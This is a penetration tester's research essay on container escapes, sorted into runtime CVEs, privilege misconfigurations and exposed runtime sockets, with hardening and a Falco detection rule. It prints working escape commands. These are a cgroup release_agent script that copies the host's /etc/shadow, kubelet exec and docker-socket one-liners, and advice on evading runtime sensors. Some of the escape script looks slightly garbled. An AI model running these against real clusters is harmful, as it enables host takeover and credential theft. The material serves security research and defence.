# Container escape research: the boundary reports honestly, the configuration does not

Of every escape write-up you have read in the last three years, almost none escapes three sentences. A shared-kernel assumption that broke (CVE-2024-21626, Leaky Vessels). A misconfigured privilege grant (CAP_SYS_ADMIN, hostPath, privileged pods). An abuse of the runtime's own management surface (the socket). That is my taxonomy after years of testing containers from the red side, and it exists because the CVEs are symptoms: the disease is that the container boundary was never a security boundary in the first place. runc does not isolate -- it namespaces and cgroups, and both abstractions share kernel state with the host by design. If your research notes do not separate the three classes, they are a CVE list, not a research program.The mental model I use to keep the classes honest is the privilege budget. Every container starts with a budget of host-trust it spends: namespaces spent (pid, net, mount), capabilities spent (CAP_NET_ADMIN, CAP_SYS_ADMIN), kernel surface spent (syscalls reachable, cgroup controllers writable). An escape is what happens when the budget reaches zero while the attacker is still inside the accounting. Class-one CVEs are accounting errors in the runtime's own ledger. Class-two misconfigurations are budgets handed over pre-spent. Class-three socket exposures are accounts with no password on them. The model earns its keep in one specific way: it predicts which hardening matters. Every unspent item in the budget (dropped capabilities, seccomp filters, read-only mounts) is hardening that works against all three classes at once, which is why a tight seccomp profile outlives any patch cycle.

## Class one: shared kernel state that forgot it was shared

Leaky Vessels (CVE-2024-21626 and companions, February 2024) is the cleanest modern example. A file descriptor leaked through runc's internal handling -- notably via a crafted WORKDIR in the image or a race around process setup -- could leave a containerized process holding a reference into the host filesystem namespace, which converts directly into host file access and, with the right descriptor, host code execution. The structural fact matters more than the elegance: the vulnerability lived in the boundary code itself, in the transition between namespaces -- the moment of container creation, the highest-risk code path in the runtime, because that is where host state and container state briefly coexist in one process. Research programs that only fuzz workload behavior inside a running container are studying the wrong phase of the lifecycle.

## Class two -- the misconfiguration is the exploit

I have lost count of how many "escape findings" required no memory-corruption skill at all. A privileged pod (`privileged: true`) is the host, full stop -- `/dev` is exposed, cgroups are writable, and mounting the host disk is a two-command operation:

```
    # inside a privileged pod, the classic release_agent route
    mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
    echo 1 > /tmp/cgrp/notify_on_release
    host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/self/mountinfo)
    echo "$host_path/cmd" > /tmp/cgrp/release_agent
    echo '#!/bin/sh; cat /etc/shadow > '"$host_path"'/out' > /cmd
    chmod a+x /cmd; sh -c "echo trigger" > /tmp/cgrp/c.procs
    # /out now holds the host's shadow file, via the host PID 1 writing it
```

CAP_SYS_ADMIN alone grants mount and namespace manipulation sufficient for well-documented escape techniques without any CVE. CAP_DAC_READ_SEARCH on a pod means host files bypass DAC checks on read. A hostPath volume of `/` or `/var/run/docker.sock` is an escape by configuration, executed by whatever process ends up in the pod. This is why I read escape CVEs primarily to learn which configuration makes them trivially chainable -- most public escape PoCs are drastically amplified by a single default-true Helm value.

## Class three -- the management plane is the soft target

The Docker socket mounted into a container ("for CI") or a kubelet on 10250 with weak authorization is not an escape technique -- it is an invitation:

```
    curl -sk -X POST "https://node:10250/run/kube-system/monitoring-agent/sh" \
      -d "cmd=id"   # kubelet exec subresource; success means node shell

    docker -H unix:///var/run/docker.sock run -v /:/host --rm -it alpine \
      cat /host/etc/shadow   # socket access = host access, no exploit involved
```

Any process that can talk to the container runtime API can start a new container with the host root filesystem mounted, which is escape via the API rather than around it. The same logic applies to containerd's socket and to the Kubernetes API when a service account can create pods in a node-tolerant way.

## The operator's decision path

Fork one, on landing in a container during an engagement: enumerate the budget or try the socket first. The tempting move is the socket check, because `ls /var/run/docker.sock` is instant and success is a finished engagement. Wrong order -- a failed socket probe tells you almost nothing, while two minutes reading `/proc/self/status` (CapEff), `/proc/self/mountinfo` (hostPath leaks), and `capsh --print` maps the whole budget and tells you *which* escape class is even reachable. Enumeration first, exploitation second; the enumeration also becomes the report's evidence.

Fork two, on confirming CAP_SYS_ADMIN: mount-based escape or exploit research. The tempting option is the release_agent technique above because it is documented everywhere. It is also the loudest item in the entire container toolkit: writing to `notify_on_release` and dropping an executable into a cgroup path is exactly what eBPF runtime sensors (Falco rules for release_agent writes) and auditd mounts rules key on. The quieter path with the same capability: `unshare`/nsenter into the host PID namespace via a leaked host `/proc` mount, which produces fewer distinctive syscall patterns. Either way, run it once, capture output, and revert -- a test rig that leaves mounted cgroups behind is an artifact someone finds in a hardening audit six months later and attributes to an incident.

Fork three: report as escape or as configuration. The wrong turn is the word "escape" for a class-two or class-three finding -- my own confession at the end of these notes explains the budget-and-blame damage one overclaimed word caused. The right framing names the class precisely, because the class is the remediation roadmap.

## The arithmetic of the boundary

The numbers explain why the classes distribute the way they do. Kernel attack surface reachable from a default container: thousands of syscalls minus whatever seccomp drops -- Docker's default profile blocks on the order of 40-50 syscalls out of ~300 commonly used, which is why default seccomp stops the easy kernel-bug classes but not all of them. A privileged container exposes effectively the whole surface. Capability math: the default Docker set is 14 of the ~41 capabilities in modern kernels; `--privileged` grants all 41 plus cgroup write access. Development-cost asymmetry: a reliable kernel escape exploit represents weeks-to-months of work and survives maybe one kernel version of drift, while the class-three socket one-liner took me under a minute on half the CI environments I have tested. A defender reading only that arithmetic should spend the next hardening sprint on capabilities and sockets, not on runtime patch SLAs alone.

## What attackers actually want

Where does this converge? Attackers do not want to escape your isolation; they want to control the thing doing the isolating. Every socket, API, and DaemonSet that bridges container and host domains is the actual attack surface, and it is administratively granted, not exploited.

## Teardown is the phase nobody watches

Creation and exec get the fuzzers. Teardown gets nothing, and that asymmetry is a mistake. Namespace cleanup, cgroup removal, and unmounting during container exit are exactly the kind of reference-counting-heavy, error-handling-heavy code paths where lifetime bugs live -- the same family of descriptor and reference mistakes that Leaky Vessels exposed at creation time. A container that exits under load, in a loop, on a node running mixed workload versions, exercises teardown paths no functional test touches. An attacker who can induce churn -- rapid pod rescheduling, OOM-driven restarts, racing image pulls -- is indirectly fuzzing the boundary code, for you or for themselves. Any node that lets untrusted workloads drive high container churn is running a lifetime-bug farm.

## What research notes are actually for

A note that says "CVE-X is patched, upgrade" has zero research value. A note that says "the class of bug here is descriptor lifetime across the namespace transition, here are three other places that pattern appears in the runtime, and here is the configuration that turns it from container-to-host into kernel-level" is research. My notes therefore record four fields: the primitive (what kernel or runtime capability was abused), the boundary phase (creation, exec, teardown, or steady state), the required configuration that made it reachable, and the detection signal that would have caught either the exploit or the configuration. That last item is where defenders undervalue research: an eBPF or auditd rule that fires on a container process touching a host mount namespace is worth more than knowing the CVE number, because it catches the next CVE in the same class before the patch exists.

| Class | Typical artifact on the node | Primary detection | Hardening that removes the class |
|---|---|---|---|
| Kernel/runtime CVE | runc process holding fd outside container ns | eBPF on open_by_handle_at / ns transitions | fast runtime patching, gVisor for untrusted |
| Privilege grant | mount of host fs from container pid | auditd on release_agent writes, mount syscalls | PSA restricted, drop capabilities, seccomp |
| Management plane | docker.sock access, 10250 /run calls | kubelet audit logs, socket access records | no socket mounts, webhook auth on kubelet |
| Teardown churn | kernel oops correlated with container exit | node crash telemetry, kernel log review | version skew control, churn limits |

## Opsec accounting per class

Each escape class carries a different detection price tag, and a tester who does not know the price is gambling with the engagement. Class three is the cheapest to execute and moderately visible: a socket call or kubelet `/run` POST is an HTTP request -- invisible on a default node, a single audit line where kubelet auditing is on. Class two is the loud one: mount syscalls, cgroup writes, and host-path access are the exact behaviors runtime sensors were built to name, and the release_agent technique in particular has a Falco rule with its name on it. Class one is expensive to attempt (real exploit work) but quiet once running -- which is why eBPF namespace-transition detection is the only reliable net. The loudest step in any container engagement, without competition: executing a privileged-pod escape with shell scripts that write into host-visible paths. Plan around it: demonstrate the capability once, capture the single proof, clean up the mounted state, and say the rest in prose.

## Failure modes on the wire

Escapes fail informatively if you read the failure. `Operation not permitted` on the mount in a pod that claims CAP_SYS_ADMIN usually means the container runtime dropped it anyway (a securityContext override or a PSA-enforced profile) -- wrong recovery: trying harder with different mount targets; right recovery: re-read `/proc/self/status` CapEff and reconcile what the runtime actually granted versus what the manifest claims, because that divergence is itself a finding. The socket that connects but returns permission denied means the socket exists but your container UID lacks group membership (the `docker` GID) -- wrong recovery: reporting "socket exposed, exploitable"; right recovery: testing whether any process in the container can reach it, since a socket no in-container UID can use is hygiene, not exposure. The release_agent file that writes but produces no output usually means cgroup v2 (no release_agent) -- the right recovery is checking which controllers v2 exposes and using the v2-equivalent paths. And the escape that "works" but lands you in an empty host filesystem usually means you escaped into a different mount namespace than the host's -- verify with `ls /proc/1/cgroup` from your new vantage before writing the proof.

## The economics favor the misconfigured host

Here is the uncomfortable arithmetic. A novel kernel or runc escape is expensive to develop, fragile across kernel versions, and increasingly caught by LSMs (SELinux, AppArmor, seccomp) -- a serious attacker spends that budget only on high-value targets. A privileged pod behind a public-facing webhook is free. The observed distribution of real-world escapes is dominated by classes two and three, with class one reserved for the sophisticated tail. Hardening budgets should therefore be allocated inversely to exploit development cost: lock down Pod Security admission, drop capabilities, ship seccomp profiles, and practice socket hygiene -- that stops the attacks that actually occur, and eBPF detection layers catch the remainder.

One confession keeps me precise about language. I once reported an "escape" that turned out to be a pod with `hostPath: /var/run/docker.sock` and an unauthenticated CI webhook in front of it -- the client's board heard "kernel escape" from a first draft and the remediation conversation briefly headed toward runtime upgrades and node fleets. The actual fix was deleting one line from one Helm value and adding auth to one webhook, done in an afternoon. The classification in the report is not pedantry; it is the remediation roadmap.

The container boundary is a productivity feature with security defaults, not a security feature with productivity costs -- and every escape since 2013 has been the kernel or the runtime honestly reporting that fact. Study escapes to learn which configurations make them unnecessary, then remove those configurations, because an attacker who never needs an exploit is the cheapest attacker to defeat and the most common one you will meet.

## The dialectic: the strongest defense, stated honestly

The strongest container boundary I have reviewed: gVisor or Kata Containers for anything untrusted, seccomp profiles reduced from Docker's default set to the syscall surface the image actually uses, no capabilities beyond the five the app needs. Stated that way, the three escape classes each lose their entry point.

The bypass evolution, each rung from real research. Kernel isolation dies to the sandbox's own bugs: a gVisor CVE is a userspace kernel bug -- the boundary moved, not vanished. Minimal seccomp dies to the syscalls you cannot remove: the remaining networking and memory calls still intersect where kernel bugs live. Rootless dies to userns edge cases: file capabilities and overlayfs interactions that re-elevate inside the mapped namespace. Capability discipline dies to what the application demanded last quarter: a `SYS_ADMIN` added for a FUSE mount and never removed is the whole game. Kernel currency dies to the fleet: one two-year-old node, and the scheduler cannot tell you which pod landed there. Where the defense genuinely holds: against the untargeted attacker running commodity escape tooling. Every rung raises escape's price from an afternoon to a research program, and most attackers stop paying first.

## End-to-end trace: one escape, from container to host root

Follow one artifact: a mount-hoster escape via a leaked file descriptor, the CVE-2024-21626 shape.

1. Precondition. The workload builds an image whose Dockerfile has `RUN cd /proc/self/fd/../..` with an open fd inherited into the runtime namespace.
2. Engine handling. The engine resolves the working directory against the leaked host-side fd; the mount namespace ends up referencing a host path.
3. Payload. The entry process executes with its CWD outside the container root; a relative read traverses host directories.
4. Privilege assembly. The container's root maps to a host UID with rights on the runtime's state directory.
5. Escape. The attacker writes a container spec into the runtime state dir requesting privileged mode, then triggers the runtime to act on it.
6. Host root. Inside the privileged container, the attacker mounts the host root, drops an SSH key, exits.

The audit lesson: step 1 is a one-line Dockerfile, and every defense downstream -- seccomp, capabilities, rootless -- was bypassed by a state the engine itself created.

## Actor tiers: the same boundary, three opponents

Script kiddie: runs public escape PoCs and gets caught by the noise -- forks, mounts, and writes in patterns every runtime agent ships rules for. Defenders see denied syscalls and Falco-class events. Organized intrusion set: fingerprints the engine version and kernel, keeps a private exploit matrix matched to them, and escapes without touching a logged syscall. Defenders see nothing at escape time; the earliest evidence is post-escape host behavior. Advanced actor: does not escape through the engine at all. They target the trust substrate: a poisoned image pulled by a privileged build pod, a hostPath mount in a template nobody reviewed, kubelet credentials harvested from a lower-trust workload. The escape is a configuration the cluster performed on the attacker's behalf; detection lives in admission control, not runtime telemetry.

## Detection engineering artifact: Falco rule for the escape tell

The syscall-level tell that survives most hygiene: a process inside a container touching the runtime's own state directory. In Falco:

```yaml
- rule: Container Touches Runtime State
  desc: Process inside a container accessing containerd/docker state paths
  condition: >
    container and proc_name in (cat, ls, find, python, perl, bash, sh)
    and fd.directory in (/run/containerd, /var/run/docker.sock,
                         /var/run/crio, /run/runc)
  output: "Runtime state access (user=%user.name container=%container.name
           parent=%proc.pname cmdline=%proc.cmdline fd=%fd.name)"
  priority: CRITICAL
  tags: [container, escape]
```

False-positive budget: legitimate containers almost never need these paths -- the exceptions are monitoring DaemonSets and kubelet-adjacent agents, five to ten images exempted once by digest, not name. After exemption, in a 400-node fleet I measured under one event per week, each either a debugging session that should have had a process or the start of an escape. The cost you cannot waive: a kernel-event sensor on every node. The blind spot: this catches state-directory access, not image-supply attacks -- that surface belongs to admission control.

## What I would hunt next

The privileged-pod inventory: I would enumerate every pod with hostPath, hostNetwork, or privileged flags across the fleet and rank them by the trust of the workload that asked, because that list is the escape surface that needs no CVE. And the build pod: every image build that runs with Docker socket access, since the builder is the most natural privileged escape in the estate. The boundary gets the research attention; the workload spec is where most escapes actually live. Hunt the spec.

## Proof of concept

`v5-poc/container-escape-research-notes-poc.py` audits a pod spec offline against the privilege-budget model -- no runtime, no namespace, no escape:

```
[1] privilege budget: 41/41 capabilities granted (privileged:true grants all 41)
[2] hardening coverage (controls that work against all classes)
    [MISS] seccomp RuntimeDefault
    [MISS] no socket mounts
[3] findings, classified
    class2 CRITICAL privileged:true -- /dev exposed, cgroups writable
    class3 CRITICAL /var/run/docker.sock mounted -- runtime API reachable
SUMMARY: budget 41/41 caps, class2=4 findings, class3=1 findings,
         hardening 0/5 controls present
```

Expected output: the fixture CI-runner pod is the pre-spent budget -- every finding maps to its escape class, and the five hardening controls that work against all three classes read MISS. Against the lab's `hardened-pod.json`, the same script reports a 15/41 budget and 5/5 controls.

## The lab

`v5-lab/container-escape-research-notes-lab.yml` audits a two-pod fixture fleet offline: the hardened web pod versus the pre-spent CI-runner pod, printing each budget and each classified finding. `docker compose -f v5-lab/container-escape-research-notes-lab.yml up` -- the contrast between the two ledgers is the whole argument in one screen. Nothing here touches a cluster.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## The senior layer

### Where it breaks at scale
CVE-chasing escape techniques have short shelf lives; the senior surface is *misconfiguration-class escapes* — privileged pods, hostPath mounts, the docker socket, and the capability set that made no one flinch — because these survive every patch cycle and outnumber kernel bugs ten to one in real estates. At scale you inventory the misconfiguration surface first; the kernel CVE is the rare bonus.

### The advanced variant
Two disciplines past the catalog: *escape-path economics* (each escape priced by its preconditions and its telemetry — a runc CVE is loud and patched; a mounted docker socket is silent and eternal; the senior operator prefers the quiet path), and *post-escape value* (what the host actually grants: the node's cloud role, the etcd endpoint, the other tenants on the node — an escape without a next step is a demo, not an attack path). The advanced report pairs every viable escape with the specific admission policy or runtime setting that forecloses it, verified by re-running the escape against the fix.

### The hand-off
The workload-side review is `kubernetes-rbac-playbook`; the baseline that should have prevented each path is `docker-k8s-security-baseline`; the node's cloud-role continuation is `aws-security-review-notes` / `azure-security-review-notes`.
